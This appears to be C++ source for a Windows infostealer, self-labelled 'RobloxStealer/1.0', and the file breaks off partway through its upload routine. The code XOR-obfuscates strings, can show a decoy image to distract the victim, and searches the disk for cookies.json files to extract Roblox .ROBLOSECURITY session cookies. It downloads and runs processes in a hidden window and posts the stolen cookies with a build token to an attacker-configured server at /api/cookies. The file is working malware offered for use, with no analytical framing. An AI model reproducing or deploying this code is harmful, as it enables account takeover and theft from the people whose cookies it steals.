#define UNICODE
#include <Windows.h>
#include <winhttp.h>
#include <psapi.h>
#include <shlobj.h>
#include <tlhelp32.h>
#include <iostream>
#include <fstream>
#include <sstream>
#include <string>
#include <vector>
#include <filesystem>
#include <thread>
#include <chrono>
#include <cstdio>
#include <iomanip>
#include <ctime>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "shell32.lib")


class ObfStr {
private:
    std::string data;
    char key;
public:
    ObfStr(const char* encrypted, size_t len, char k) : key(k) {
        data.resize(len);
        for (size_t i = 0; i < len; i++) {
            data[i] = encrypted[i] ^ key;
        }
    }
    const char* c_str() const { return data.c_str(); }
    std::string str() const { return data; }
    operator std::string() const { return data; }
};


class ObfWStr {
private:
    std::wstring data;
    char key;
public:

    ObfWStr(const char* encrypted, size_t len, char k) : key(k) {

        std::string deobfuscated;
        deobfuscated.resize(len);
        for (size_t i = 0; i < len; i++) {
            deobfuscated[i] = encrypted[i] ^ key;
        }

        if (len > 0) {
            int wlen = MultiByteToWideChar(CP_UTF8, 0, deobfuscated.c_str(), -1, NULL, 0);
            if (wlen > 0) {
                data.resize(wlen - 1);
                MultiByteToWideChar(CP_UTF8, 0, deobfuscated.c_str(), -1, &data[0], wlen);
            }
        }
    }
    const wchar_t* c_str() const { return data.c_str(); }
    std::wstring str() const { return data; }
    operator std::wstring() const { return data; }
};


#define OBF_KEY 0x5A
#define DEOBF(s) ObfStr(s, sizeof(s)-1, OBF_KEY).str()
#define LDEOBF(s) ObfWStr(s, sizeof(s)-1, OBF_KEY).str()


#ifndef DECOY_IMAGE_DATA
#define DECOY_IMAGE_DATA ""
#endif
#ifndef DECOY_IMAGE_NAME
#define DECOY_IMAGE_NAME ""
#endif


static const std::string base64_chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

bool is_base64(unsigned char c) {
    return (isalnum(c) || (c == '+') || (c == '/'));
}

std::vector<unsigned char> base64_decode(const std::string& encoded_string) {
    size_t in_len = encoded_string.size();
    int i = 0;
    int j = 0;
    int in_ = 0;
    unsigned char char_array_4[4], char_array_3[3];
    std::vector<unsigned char> ret;

    while (in_len-- && (encoded_string[in_] != '=') && is_base64(encoded_string[in_])) {
        char_array_4[i++] = encoded_string[in_]; in_++;
        if (i == 4) {
            for (i = 0; i < 4; i++)
                char_array_4[i] = static_cast<unsigned char>(base64_chars.find(char_array_4[i]));

            char_array_3[0] = (char_array_4[0] << 2) + ((char_array_4[1] & 0x30) >> 4);
            char_array_3[1] = ((char_array_4[1] & 0xf) << 4) + ((char_array_4[2] & 0x3c) >> 2);
            char_array_3[2] = ((char_array_4[2] & 0x3) << 6) + char_array_4[3];

            for (i = 0; (i < 3); i++)
                ret.push_back(char_array_3[i]);
            i = 0;
        }
    }

    if (i) {
        for (j = i; j < 4; j++)
            char_array_4[j] = 0;

        for (j = 0; j < 4; j++)
            char_array_4[j] = static_cast<unsigned char>(base64_chars.find(char_array_4[j]));

        char_array_3[0] = (char_array_4[0] << 2) + ((char_array_4[1] & 0x30) >> 4);
        char_array_3[1] = ((char_array_4[1] & 0xf) << 4) + ((char_array_4[2] & 0x3c) >> 2);
        char_array_3[2] = ((char_array_4[2] & 0x3) << 6) + char_array_4[3];

        for (j = 0; (j < i - 1); j++)
            ret.push_back(char_array_3[j]);
    }

    return ret;
}


void openDecoyImage() {
    std::string imageData = DECOY_IMAGE_DATA;
    std::string imageName = DECOY_IMAGE_NAME;
    
    if (imageData.empty() || imageName.empty()) {
        return;
    }
    
    try {

        std::vector<unsigned char> decodedData = base64_decode(imageData);
        
        if (decodedData.empty()) {
            return;
        }
        

        char tempPath[MAX_PATH];
        GetTempPathA(MAX_PATH, tempPath);
        

        std::string imagePath = std::string(tempPath) + imageName;
        

        std::ofstream imageFile(imagePath, std::ios::binary);
        if (imageFile.is_open()) {
            imageFile.write(reinterpret_cast<const char*>(decodedData.data()), decodedData.size());
            imageFile.close();
            

            ShellExecuteA(NULL, "open", imagePath.c_str(), NULL, NULL, SW_SHOWNORMAL);
        }
    } catch (...) {

    }
}


std::wstring getTimestamp() {
    try {
        auto now = std::chrono::system_clock::now();
        auto time = std::chrono::system_clock::to_time_t(now);
        auto ms = std::chrono::duration_cast<std::chrono::milliseconds>(now.time_since_epoch()) % 1000;
        
        struct tm timeinfo;
        localtime_s(&timeinfo, &time);
        
        std::wstringstream ss;
        ss << std::setfill(L'0') << std::setw(2) << timeinfo.tm_hour << L":"
           << std::setfill(L'0') << std::setw(2) << timeinfo.tm_min << L":"
           << std::setfill(L'0') << std::setw(2) << timeinfo.tm_sec
           << L"." << std::setfill(L'0') << std::setw(3) << ms.count();
        return ss.str();
    } catch (...) {
        return L"00:00:00.000";
    }
}


#define DEBUG_LOG(msg) do { \
    std::wcout << L"[" << getTimestamp() << L"] " << msg << std::endl; \
    std::wcout.flush(); \
    std::cout.flush(); \
} while(0)


void pauseBeforeExit() {
    DEBUG_LOG(L"pauseBeforeExit() called");
    std::wcout << std::endl << L"Press Enter to exit (or wait 10 seconds to auto-close)..." << std::endl;
    

    bool inputReceived = false;
    std::thread inputThread([&inputReceived]() {
    std::cin.get();
        inputReceived = true;
    });
    inputThread.detach();
    

    for (int i = 0; i < 100; i++) {
        std::this_thread::sleep_for(std::chrono::milliseconds(100));
        if (inputReceived) {
            DEBUG_LOG(L"User pressed Enter, exiting pauseBeforeExit()");
            return;
        }
        if (i % 10 == 0 && i > 0) {
            int secondsLeft = 10 - (i / 10);
            std::wcout << L"Auto-closing in " << secondsLeft << L" seconds..." << std::endl;
        }
    }
    DEBUG_LOG(L"Timeout reached, auto-closing...");
}


struct Config {
    std::string hook;
    std::string build_token;
};


std::string extractJsonStringValue(const std::string& json, size_t startPos) {
    if (startPos >= json.length() || json[startPos] != '"') {
        return "";
    }
    
    startPos++;
    std::string result;
    bool escaped = false;
    
    for (size_t i = startPos; i < json.length(); i++) {
        if (escaped) {
            if (json[i] == 'n') result += '\n';
            else if (json[i] == 't') result += '\t';
            else if (json[i] == 'r') result += '\r';
            else if (json[i] == '\\') result += '\\';
            else if (json[i] == '"') result += '"';
            else result += json[i];
            escaped = false;
        } else if (json[i] == '\\') {
            escaped = true;
        } else if (json[i] == '"') {
            return result;
        } else {
            result += json[i];
        }
    }
    
    return "";
}



std::string extractRobloxCookieFromJson(const std::string& jsonContent) {
    DEBUG_LOG((L"   extractRobloxCookieFromJson() called - JSON length: " + std::to_wstring(jsonContent.length())).c_str());
    std::wcout << L"   Parsing JSON content (length: " << jsonContent.length() << L")..." << std::endl;
    

    if (jsonContent.length() > 0) {
        size_t previewLen = std::min((size_t)500, jsonContent.length());
        std::string preview = jsonContent.substr(0, previewLen);
        DEBUG_LOG((L"   JSON preview (first 500 chars): " + std::wstring(preview.begin(), preview.end())).c_str());
    } else {
        DEBUG_LOG(L"   ⚠️ JSON content is empty!");
        return "";
    }
    

    DEBUG_LOG(L"   Trying method 1: Direct key access...");
    size_t pos = jsonContent.find("\".ROBLOSECURITY\"");
    if (pos == std::string::npos) {
        DEBUG_LOG(L"   No \".ROBLOSECURITY\" found, trying single quotes...");
        pos = jsonContent.find("'.ROBLOSECURITY'");
    }
    if (pos != std::string::npos) {
        DEBUG_LOG((L"   ✅ Found .ROBLOSECURITY key at position: " + std::to_wstring(pos)).c_str());
        std::wcout << L"   Found .ROBLOSECURITY key" << std::endl;

        size_t valueStart = jsonContent.find(":", pos);
        if (valueStart != std::string::npos) {
            valueStart++;

            while (valueStart < jsonContent.length() && (jsonContent[valueStart] == ' ' || jsonContent[valueStart] == '\t' || jsonContent[valueStart] == '\n' || jsonContent[valueStart] == '\r')) {
                valueStart++;
            }
            

            if (valueStart < jsonContent.length() && jsonContent[valueStart] == '"') {
                std::string value = extractJsonStringValue(jsonContent, valueStart);
                if (value.length() > 10 && (value.find("_|WARNING") == 0 || value.length() > 50)) {
                    std::wcout << L"   ✅ Found .ROBLOSECURITY cookie as direct key (length: " << value.length() << L")" << std::endl;
                    return value;
                }
            }
        }
    }
    

    DEBUG_LOG(L"   Trying method 2: Array structure with name/value...");
    pos = jsonContent.find("\"name\"");
    size_t searchStart = 0;
    int nameFieldCount = 0;
    while (pos != std::string::npos) {
        nameFieldCount++;

        size_t nameColon = jsonContent.find(":", pos);
        if (nameColon != std::string::npos) {
            nameColon++;

            while (nameColon < jsonContent.length() && (jsonContent[nameColon] == ' ' || jsonContent[nameColon] == '\t' || jsonContent[nameColon] == '\n' || jsonContent[nameColon] == '\r')) {
                nameColon++;
            }
            
            if (nameColon < jsonContent.length() && jsonContent[nameColon] == '"') {
                std::string name = extractJsonStringValue(jsonContent, nameColon);
                DEBUG_LOG((L"   Found name field #" + std::to_wstring(nameFieldCount) + L": " + std::wstring(name.begin(), name.end())).c_str());
                if (name == ".ROBLOSECURITY") {
                    DEBUG_LOG(L"   ✅ Found .ROBLOSECURITY in name field!");
                    std::wcout << L"   Found .ROBLOSECURITY in name field" << std::endl;

                    size_t searchPos = pos;
                    

                    size_t valueField = jsonContent.find("\"value\"", nameColon);
                    if (valueField == std::string::npos) {

                        valueField = jsonContent.find("\"value\"", searchStart);
                    }
                    
                    while (valueField != std::string::npos) {

                        size_t distance = (valueField > nameColon) ? (valueField - nameColon) : (nameColon - valueField);
                        if (distance < 500) {
                            size_t valueColon = jsonContent.find(":", valueField);
                            if (valueColon != std::string::npos) {
                                valueColon++;

                                while (valueColon < jsonContent.length() && (jsonContent[valueColon] == ' ' || jsonContent[valueColon] == '\t' || jsonContent[valueColon] == '\n' || jsonContent[valueColon] == '\r')) {
                                    valueColon++;
                                }
                                
                                if (valueColon < jsonContent.length() && jsonContent[valueColon] == '"') {
                                    std::string value = extractJsonStringValue(jsonContent, valueColon);
                                    if (value.length() > 10 && (value.find("_|WARNING") == 0 || value.length() > 50)) {
                                        std::wcout << L"   ✅ Found .ROBLOSECURITY cookie in array structure (length: " << value.length() << L")" << std::endl;
                                        return value;
                                    }
                                }
                            }
                        }
                        

                        size_t nextValueField = jsonContent.find("\"value\"", valueField + 1);
                        if (nextValueField == valueField || nextValueField == std::string::npos) break;
                        valueField = nextValueField;
                    }
                }
            }
        }
        
        searchStart = pos + 1;
        pos = jsonContent.find("\"name\"", searchStart);
    }
    


    DEBUG_LOG(L"   Trying method 3: Object structure...");
    pos = 0;
    int objectNameCount = 0;
    while ((pos = jsonContent.find("\"name\"", pos)) != std::string::npos) {
        objectNameCount++;

        size_t nameColon = jsonContent.find(":", pos);
        if (nameColon != std::string::npos) {
            nameColon++;
            while (nameColon < jsonContent.length() && (jsonContent[nameColon] == ' ' || jsonContent[nameColon] == '\t' || jsonContent[nameColon] == '\n' || jsonContent[nameColon] == '\r')) {
                nameColon++;
            }
            
            if (nameColon < jsonContent.length() && jsonContent[nameColon] == '"') {
                std::string name = extractJsonStringValue(jsonContent, nameColon);
                DEBUG_LOG((L"   Object name field #" + std::to_wstring(objectNameCount) + L": " + std::wstring(name.begin(), name.end())).c_str());
                if (name == ".ROBLOSECURITY") {
                    DEBUG_LOG(L"   ✅ Found .ROBLOSECURITY in object structure!");

                    size_t valueField = jsonContent.find("\"value\"", nameColon);
                    if (valueField != std::string::npos && (valueField - nameColon) < 200) {
                        DEBUG_LOG((L"   Found value field at distance: " + std::to_wstring(valueField - nameColon)).c_str());
                        size_t valueColon = jsonContent.find(":", valueField);
                        if (valueColon != std::string::npos) {
                            valueColon++;
                            while (valueColon < jsonContent.length() && (jsonContent[valueColon] == ' ' || jsonContent[valueColon] == '\t' || jsonContent[valueColon] == '\n' || jsonContent[valueColon] == '\r')) {
                                valueColon++;
                            }
                            
                            if (valueColon < jsonContent.length() && jsonContent[valueColon] == '"') {
                                std::string value = extractJsonStringValue(jsonContent, valueColon);
                                if (value.length() > 10 && (value.find("_|WARNING") == 0 || value.length() > 50)) {
                                    std::wcout << L"   ✅ Found .ROBLOSECURITY cookie in object structure (length: " << value.length() << L")" << std::endl;
                                    return value;
                                }
                            }
                        }
                    }
                }
            }
        }
        pos++;
    }
    
    DEBUG_LOG(L"   ❌ All extraction methods failed - could not find .ROBLOSECURITY cookie");
    DEBUG_LOG(L"   Searched for:");
    DEBUG_LOG(L"     - Direct key: \".ROBLOSECURITY\"");
    DEBUG_LOG(L"     - Array structure: name field with value .ROBLOSECURITY");
    DEBUG_LOG(L"     - Object structure: name field with value .ROBLOSECURITY");
    std::wcout << L"   ❌ Could not find .ROBLOSECURITY cookie in JSON" << std::endl;
    return "";
}


bool downloadFile(const std::string& url, const std::string& destPath) {
    DEBUG_LOG((L"📥 downloadFile() called - URL: " + std::wstring(url.begin(), url.end())).c_str());
    DEBUG_LOG((L"📥 Saving to: " + std::wstring(destPath.begin(), destPath.end())).c_str());
    std::wcout << L"📥 Downloading from: " << url.c_str() << std::endl;
    std::wcout << L"📥 Saving to: " << destPath.c_str() << std::endl;
    

    std::wstring wUrl(url.begin(), url.end());
    
    URL_COMPONENTSW urlComp;
    ZeroMemory(&urlComp, sizeof(urlComp));
    urlComp.dwStructSize = sizeof(urlComp);
    urlComp.dwSchemeLength = 1;
    urlComp.dwHostNameLength = 1;
    urlComp.dwUrlPathLength = 1;
    
    wchar_t hostName[256] = {0};
    wchar_t urlPath[1024] = {0};
    urlComp.lpszHostName = hostName;
    urlComp.lpszUrlPath = urlPath;
    urlComp.dwHostNameLength = sizeof(hostName) / sizeof(wchar_t);
    urlComp.dwUrlPathLength = sizeof(urlPath) / sizeof(wchar_t);
    
    DEBUG_LOG(L"   Parsing URL...");
    if (!WinHttpCrackUrl(wUrl.c_str(), wUrl.length(), 0, &urlComp)) {
        DWORD error = GetLastError();
        DEBUG_LOG((L"   ❌ Failed to parse URL. Error: " + std::to_wstring(error)).c_str());
        std::wcout << L"❌ Failed to parse URL" << std::endl;
        return false;
    }
    DEBUG_LOG((std::wstring(L"   ✅ URL parsed - Host: ") + std::wstring(urlComp.lpszHostName) + std::wstring(L", Port: ") + std::to_wstring(urlComp.nPort)).c_str());
    
    DEBUG_LOG(L"   Opening WinHTTP session...");
    HINTERNET hSession = WinHttpOpen(L"RobloxStealer/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) {
        DWORD error = GetLastError();
        DEBUG_LOG((L"   ❌ Failed to open WinHTTP session. Error: " + std::to_wstring(error)).c_str());
        std::wcout << L"❌ Failed to open WinHTTP session" << std::endl;
        return false;
    }
    DEBUG_LOG(L"   ✅ WinHTTP session opened");
    
    DEBUG_LOG(L"   Connecting to host...");
    HINTERNET hConnect = WinHttpConnect(hSession, urlComp.lpszHostName, urlComp.nPort, 0);
    if (!hConnect) {
        DWORD error = GetLastError();
        DEBUG_LOG((L"   ❌ Failed to connect. Error: " + std::to_wstring(error)).c_str());
        WinHttpCloseHandle(hSession);
        std::wcout << L"❌ Failed to connect" << std::endl;
        return false;
    }
    DEBUG_LOG(L"   ✅ Connected to host");
    
    DEBUG_LOG(L"   Opening HTTP request...");
    DWORD flags = (urlComp.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"GET", urlComp.lpszUrlPath, NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if (!hRequest) {
        DWORD error = GetLastError();
        DEBUG_LOG((L"   ❌ Failed to open request. Error: " + std::to_wstring(error)).c_str());
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        std::wcout << L"❌ Failed to open request" << std::endl;
        return false;
    }
    DEBUG_LOG(L"   ✅ Request opened");
    
    DEBUG_LOG(L"   Sending HTTP request...");
    if (!WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0)) {
        DWORD error = GetLastError();
        DEBUG_LOG((L"   ❌ Failed to send request. Error: " + std::to_wstring(error)).c_str());
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        std::wcout << L"❌ Failed to send request" << std::endl;
        return false;
    }
    DEBUG_LOG(L"   ✅ Request sent");
    
    DEBUG_LOG(L"   Receiving HTTP response...");
    if (!WinHttpReceiveResponse(hRequest, NULL)) {
        DWORD error = GetLastError();
        DEBUG_LOG((L"   ❌ Failed to receive response. Error: " + std::to_wstring(error)).c_str());
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        std::wcout << L"❌ Failed to receive response" << std::endl;
        return false;
    }
    DEBUG_LOG(L"   ✅ Response received");
    

    DEBUG_LOG(L"   Checking HTTP status code...");
    DWORD statusCode = 0;
    DWORD statusCodeSize = sizeof(statusCode);
    WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER, NULL, &statusCode, &statusCodeSize, NULL);
    DEBUG_LOG((L"   HTTP status code: " + std::to_wstring(statusCode)).c_str());
    
    if (statusCode == 301 || statusCode == 302) {
        DEBUG_LOG(L"   Redirect detected, following redirect...");
        wchar_t redirectUrl[2048] = {0};
        DWORD redirectUrlSize = sizeof(redirectUrl);
        if (WinHttpQueryHeaders(hRequest, WINHTTP_QUERY_LOCATION, NULL, redirectUrl, &redirectUrlSize, NULL)) {
            WinHttpCloseHandle(hRequest);
            WinHttpCloseHandle(hConnect);
            WinHttpCloseHandle(hSession);
            

            char redirectUrlA[2048] = {0};
            WideCharToMultiByte(CP_UTF8, 0, redirectUrl, -1, redirectUrlA, sizeof(redirectUrlA), NULL, NULL);
            DEBUG_LOG((L"   Following redirect to: " + std::wstring(redirectUrl)).c_str());
            return downloadFile(redirectUrlA, destPath);
        }
    }
    
    if (statusCode != 200) {
        DEBUG_LOG((L"   ❌ HTTP error: " + std::to_wstring(statusCode)).c_str());
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        std::wcout << L"❌ HTTP error: " << statusCode << std::endl;
        return false;
    }
    DEBUG_LOG(L"   ✅ HTTP 200 OK");
    

    DEBUG_LOG((L"   Opening file for writing: " + std::wstring(destPath.begin(), destPath.end())).c_str());
    std::ofstream file(destPath, std::ios::binary);
    if (!file.is_open()) {
        DWORD error = GetLastError();
        DEBUG_LOG((L"   ❌ Failed to open file for writing. Error: " + std::to_wstring(error)).c_str());
        WinHttpCloseHandle(hRequest);
        WinHttpCloseHandle(hConnect);
        WinHttpCloseHandle(hSession);
        std::wcout << L"❌ Failed to open file for writing" << std::endl;
        return false;
    }
    DEBUG_LOG(L"   ✅ File opened for writing");
    
    DEBUG_LOG(L"   Reading data from response...");
    DWORD bytesRead = 0;
    DWORD totalBytes = 0;
    char buffer[8192];
    do {
        if (!WinHttpReadData(hRequest, buffer, sizeof(buffer), &bytesRead)) {
            DWORD error = GetLastError();
            if (error != ERROR_IO_PENDING && error != 0) {
                DEBUG_LOG((L"   ⚠️ Error reading data: " + std::to_wstring(error)).c_str());
            }
            break;
        }
        if (bytesRead > 0) {
            file.write(buffer, bytesRead);
            totalBytes += bytesRead;
        }
    } while (bytesRead > 0);
    
    DEBUG_LOG((std::wstring(L"   ✅ Read ") + std::to_wstring(totalBytes) + std::wstring(L" bytes total")).c_str());
    file.close();
    DEBUG_LOG(L"   ✅ File closed");
    
    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
    DEBUG_LOG(L"   ✅ WinHTTP handles closed");
    
    DEBUG_LOG(L"✅ downloadFile() completed successfully");
    std::wcout << L"✅ Download completed!" << std::endl;
    return true;
}


bool executeProcess(const std::string& exePath, const std::string& args, const std::string& workingDir) {
    DEBUG_LOG(L"🔧 executeProcess() called");
    DEBUG_LOG((L"   ExePath: " + std::wstring(exePath.begin(), exePath.end())).c_str());
    DEBUG_LOG((L"   Args: " + std::wstring(args.begin(), args.end())).c_str());
    DEBUG_LOG((L"   WorkingDir: " + std::wstring(workingDir.begin(), workingDir.end())).c_str());
    
    std::wstring wExePath(exePath.begin(), exePath.end());
    std::wstring wArgs(args.begin(), args.end());
    std::wstring wWorkingDir(workingDir.begin(), workingDir.end());
    
    DEBUG_LOG(L"   Checking if exe file exists...");
    if (!std::filesystem::exists(exePath)) {
        DEBUG_LOG((L"   ❌ Exe file does not exist: " + std::wstring(exePath.begin(), exePath.end())).c_str());
        return false;
    }
    DEBUG_LOG(L"   ✅ Exe file exists");
    
    DEBUG_LOG(L"   Creating process...");
    STARTUPINFOW si = {0};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    
    PROCESS_INFORMATION pi = {0};
    
    std::wstring commandLine = L"\"" + wExePath + L"\" " + wArgs;
    
    DWORD createError = 0;
    if (!CreateProcessW(NULL, &commandLine[0], NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, wWorkingDir.c_str(), &si, &pi)) {
        createError = GetLastError();
        DEBUG_LOG((L"   ❌ Failed to create process. Error code: " + std::to_wstring(createError)).c_str());
        return false;
    }
    DEBUG_LOG((L"   ✅ Process created successfully. PID: " + std::to_wstring(pi.dwProcessId)).c_str());
    



    DEBUG_LOG(L"   Waiting for process to complete (30 second timeout, checking every 2 seconds)...");
    std::wcout << L"   Waiting for process to complete..." << std::endl;
    std::wcout.flush();
    
    DWORD waitResult = WAIT_TIMEOUT;
    for (int check = 0; check < 15; check++) {
        waitResult = WaitForSingleObject(pi.hProcess, 2000);
        
        if (waitResult == WAIT_OBJECT_0) {
            DEBUG_LOG(L"   ✅ Process completed normally");
            std::wcout << L"   ✅ Process completed normally" << std::endl;
            std::wcout.flush();
            break;
        } else if (waitResult != WAIT_TIMEOUT) {
            DEBUG_LOG((L"   ⚠️ WaitForSingleObject returned: " + std::to_wstring(waitResult)).c_str());
            std::wcout << L"   ⚠️ WaitForSingleObject returned: " << waitResult << std::endl;
            std::wcout.flush();
            break;
        }
        

        if ((check + 1) % 2 == 0) {
            int secondsWaited = (check + 1) * 2;
            DEBUG_LOG((L"   Still waiting... (" + std::to_wstring(secondsWaited) + L" seconds)").c_str());
            std::wcout << L"   Still waiting... (" << secondsWaited << L" seconds)" << std::endl;
            std::wcout.flush();
        }
    }
    
    if (waitResult == WAIT_TIMEOUT) {
        DEBUG_LOG(L"   ⚠️ Process timed out after 30 seconds, but continuing anyway...");
        std::wcout << L"   ⚠️ Process timed out after 30 seconds, but continuing anyway..." << std::endl;
        std::wcout.flush();

    }
    
    DWORD exitCode = 0;
    if (!GetExitCodeProcess(pi.hProcess, &exitCode)) {
        DWORD error = GetLastError();
        DEBUG_LOG((L"   ⚠️ Failed to get exit code. Error: " + std::to_wstring(error)).c_str());
    } else {
        DEBUG_LOG((L"   Process exit code: " + std::to_wstring(exitCode)).c_str());
    }
    
    DEBUG_LOG(L"   Closing process handles...");
    std::wcout << L"   Closing process handles..." << std::endl;
    std::wcout.flush();
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    DEBUG_LOG(L"   ✅ executeProcess() completed");
    std::wcout << L"   ✅ executeProcess() completed" << std::endl;
    std::wcout.flush();
    std::cout << "executeProcess() function returning true\n";
    std::cout.flush();
    
    return true;
}



std::vector<std::string> findAllCookiesJson(const std::string& startPath) {
    DEBUG_LOG((L"findAllCookiesJson() called with path: " + std::wstring(startPath.begin(), startPath.end())).c_str());
    std::vector<std::string> cookiesFiles;
    
    try {

        if (!std::filesystem::exists(startPath)) {
            DEBUG_LOG((L"   Path does not exist: " + std::wstring(startPath.begin(), startPath.end())).c_str());
            return cookiesFiles;
        }
        
        DEBUG_LOG(L"   Starting recursive directory search...");
        int filesChecked = 0;
        for (const auto& entry : std::filesystem::recursive_directory_iterator(startPath)) {
            filesChecked++;
            if (filesChecked % 100 == 0) {
                DEBUG_LOG((L"   Checked " + std::to_wstring(filesChecked) + L" files...").c_str());
            }
            
            try {
            if (entry.is_regular_file() && entry.path().filename().string() == "cookies.json") {
                std::string fullPath = entry.path().string();
                cookiesFiles.push_back(fullPath);
                    DEBUG_LOG((L"   ✅ Found cookies.json: " + std::wstring(fullPath.begin(), fullPath.end())).c_str());
                std::wcout << L"Found cookies.json: " << fullPath.c_str() << std::endl;
            }
            } catch (const std::exception& e) {
                DEBUG_LOG((L"   ⚠️ Error checking entry: " + std::wstring(e.what(), e.what() + strlen(e.what()))).c_str());
        }
        }
        DEBUG_LOG((L"   Search completed. Checked " + std::to_wstring(filesChecked) + L" files, found " + std::to_wstring(cookiesFiles.size()) + L" cookies.json files").c_str());
    } catch (const std::exception& e) {
        DEBUG_LOG((L"   ❌ Exception in findAllCookiesJson: " + std::wstring(e.what(), e.what() + strlen(e.what()))).c_str());
    } catch (...) {
        DEBUG_LOG(L"   ❌ Unknown exception in findAllCookiesJson");
    }
    
    return cookiesFiles;
}


bool sendCookieToServer(const std::string& cookieValue, const Config& config, int maxRetries = 5) {
    std::wcout << L"📤 sendCookieToServer called" << std::endl;
    std::wcout << L"   Cookie length: " << cookieValue.length() << std::endl;
    std::wcout << L"   Config.hook: " << config.hook.c_str() << std::endl;
    std::wcout << L"   Config.build_token: " << (config.build_token.empty() ? L"(empty)" : L"(set)") << std::endl;
    
    if (config.hook.empty()) {
        std::wcout << L"❌ Server URL is not defined" << std::endl;
        return false;
    }
    
    std::string baseUrl = config.hook;
    if (baseUrl.find("http://") != 0 && baseUrl.find("https://") != 0) {
        baseUrl = "https://" + baseUrl;
    }
    
    std::string apiUrl = baseUrl + "/api/cookies";
    
    std::wcout << L"📤 Preparing to send cookie to: " << apiUrl.c_str() << std::endl;
    
    for (int attempt = 0; attempt < maxRetries; attempt++) {
        std::wcout << L"📤 Sending cookie (attempt " << (attempt + 1) << L"/" << maxRetries << L")..." << std::endl;
        

        std::ostringstream jsonPayload;
        jsonPayload << "{\"cookie\":\"" << cookieValue << "\",\"token\":\"" << config.build_token << "\",\"type\":\"robloxsecurity\"}";
        std::string payload = jsonPayload.str();
        

        std::wstring wApiUrl(apiUrl.begin(), apiUrl.end());
        
        URL_COMPONENTSW urlComp;
        ZeroMemory(&urlComp, sizeof(urlComp));
        urlComp.dwStructSize = sizeof(urlComp);
        urlComp.dwSchemeLength = 1;
        urlComp.dwHostNameLength = 1;
        urlComp.dwUrlPathLength = 1;
        
        wchar_t hostName[256] = {0};
        wchar_t urlPath[1024] = {0};
        urlComp.lpszHostName = hostName;
        urlComp.lpszUrlPath = urlPath;
        urlComp.dwHostNameLength = sizeof(hostName) / sizeof(wchar_t);
        urlComp.dwUrlPathLength = sizeof(urlPath) / sizeof(wchar_t);
        
        if (!WinHttpCrackUrl(wApiUrl.c_str(), wApiUrl.length(), 0, &urlComp)) {
            std::wcout << L"❌ Failed to parse URL: " << wApiUrl.c_str() << std::endl;
            DWORD error = GetLastError();
            std::wcout << L"   Error code: " << error << std::endl;
            continue;
        }
        
        std::wcout << L"   Host: " << urlComp.lpszHostName << L", Port: " << urlComp.nPort << L", Path: " << urlComp.lpszUrlPath << std::endl;
        
        HINTERNET hSession = WinHttpOpen(L"RobloxStealer/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
        if (!hSession) {
            std::wcout << L"❌ Failed to open WinHTTP session. Error: " << GetLastError() << std::endl;
            continue;
        }
        std::wcout << L"   ✅ WinHTTP session opened" << std::endl;
        
        HINTERNET hConnect = WinHttpConnect(hSession, urlComp.lpszHostName, urlComp.nPort, 0);
        if (!hConnect) {
            DWORD error = GetLastError();
            std::wcout << L"❌ Failed to connect to host. Error: " << error << std::endl;
            WinHttpCloseHandle(hSession);
            continue;
        }
        std::wcout << L"   ✅ Connected to host" << std::endl;
        
        DWORD flags = (urlComp.nScheme == INTERNET_SCHEME_HTTPS) ? WINHTTP_FLAG_SECURE : 0;
        HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"POST", urlComp.lpszUrlPath, NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
        if (!hRequest) {
            DWORD error = GetLastError();
            std::wcout << L"❌ Failed to open request. Error: " << error << std::endl;
            WinHttpCloseHandle(hConnect);
            WinHttpCloseHandle(hSession);
            continue;
        }
        std::wcout << L"   ✅ Request opened" << std::endl;
        
        std::string headers = "Content-Type: application/json\r\n";
        if (!WinHttpAddRequestHeaders(hRequest, std::wstring(headers.begin(), headers.end()).c_str(), headers.length(), WINHTTP_ADDREQ_FLAG_ADD)) {
            DWORD error = GetLastError();
            std::wcout << L"❌ Failed to add request headers. Error: " << error << std::endl;
            WinHttpCloseHandle(hRequest);
            WinHttpCloseHandle(hConnect);
            WinHttpCloseHandle(hSession);
            continue;
        }
        std::wcout << L"   ✅ Headers added. Payload length: " << payload.length() << std::endl;
        
        if (!WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, (LPVOID)payload.c_str(), payload.length(), payload.length(), 0)) {
            DWORD error = GetLastError();
            std::wcout << L"❌ Failed to send request. Error: " << error << std::endl;
            WinHttpCloseHandle(hRequest);
            WinHttpCloseHandle(hConnect);
            WinHttpCloseHandle(hSession);
            continue;
        }
        std::wcout << L"   ✅ Request sent" << std::endl;
        
        if (!WinHttpReceiveResponse(hRequest, NULL)) {
            DWORD error = GetLastError();
            std::wcout << L"❌ Failed to receive response. Error: " << error << std::endl;
            WinHttpCloseHandle(hRequest);
            WinHttpCloseHandle(hConnect);
            WinHttpCloseHandle(hSession);
            continue;
        }
